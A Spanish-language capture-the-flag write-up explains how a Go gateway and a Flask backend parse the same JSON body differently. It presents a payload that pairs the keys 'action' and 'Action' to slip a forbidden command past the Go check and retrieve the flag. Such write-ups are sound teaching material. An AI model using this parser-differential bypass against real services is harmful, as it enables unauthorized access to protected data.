---
title: "Explotando servicios de validacion"
date: 2026-12-11 
excerpt: "Challenge propuesto en el meetup de FDIst"
header:
    overlay_image: /assets/images/ctfs/cosmic/banner.jpg
    overlay_filter: 0.5 
    teaser: /assets/images/ctfs/cosmic/banner.jpg
toc: true
toc_label: "Contenido"
toc_icon: "list"
toc_sticky: true
---
Este challenge me ha frito el cerebro la verdad. 

Tenemos, dos archivos interesantes en el backend:
main.go y app.py , siguen esta estructura:
```text
Navegador  →  Go :8080  →  Python/Flask :8081
             (portero)      (ejecutor)
```
# Validación de go:
El body que enviamos en la petición es el siguiente:

```json
{"action":"getcosmic"}
```


```go
switch requestData.Action {
case "getcosmic":
    resp, err := http.Post("http://localhost:8081/execute", "application/json", bytes.NewBuffer(body))
    ...
case "getSecureCode":
    w.Write([]byte("Access denied: Invalid security clearance"))
default:
    http.Error(w, "Invalid command", http.StatusBadRequest)
}
```

 Lo que se reenvia al servicio de python es solo getcosmic. : Go valida una interpretación del JSON, pero Python recibe y ejecuta **otra interpretación del mismo body**.
 ```python
 data = request.get_json()

if 'action' not in data:
    return jsonify({"error": "No command received"}), 400

if data['action'] == "getcosmic":
    anomaly = random.choice(COSMIC_ANOMALIES)
    return jsonify(anomaly)
elif data['action'] == "getSecureCode":
    return jsonify({
        "flag": os.getenv("FLAG", "HTB{flag_not_set}"),
        "name": "Captain's Log",
        "src": "..."
    })
 ```
Go solo permite que pase getcosmic pero python solo deja pasar lo que reciba que le haya enviado osea lo que venga en `data['action']`. Osea que:

- Python accede a `data['action']` directamente. **Los diccionarios en Python son case-sensitive**: `action` y `Action` son claves distintas.
    
- No vuelve a validar. Confía en que Go ya lo hizo.
    
- Si ve `getSecureCode`, devuelve la flag en el JSON.
Entonces si construimos un payload que haga que la parte de GO lea lo que sea que le pasemos por action y a python lo que haga que se active el elif de "getSecureCode" deberiamos recibir la flag en cuestión? 
```json
{
  "action": "getSecureCode",
  "Action": "getcosmic"
}
```
Y si, es así. Obtenemos la flag
